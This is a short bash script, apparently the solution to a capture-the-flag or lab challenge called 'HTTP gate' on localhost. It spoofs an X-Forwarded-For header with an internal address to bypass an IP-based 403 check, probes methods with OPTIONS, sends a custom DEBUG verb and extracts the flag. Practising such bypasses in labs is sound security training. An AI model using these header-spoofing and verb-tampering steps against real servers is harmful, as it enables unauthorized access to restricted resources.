#!/usr/bin/env bash
# 06 HTTP gate from a Kali terminal: read the 403 and its headers, spoof X-Forwarded-For, OPTIONS, custom verb.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/http/gate
curl -si $U | grep -E 'HTTP/|Vary|internal'
curl -si -H 'X-Forwarded-For: 10.0.0.5' $U | head -1
curl -si -X OPTIONS -H 'X-Forwarded-For: 10.0.0.5' $U | grep -i '^allow'
curl -s -X DEBUG -H 'X-Forwarded-For: 10.0.0.5' $U | tee /tmp/wk/w06; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w06 | head -1)"
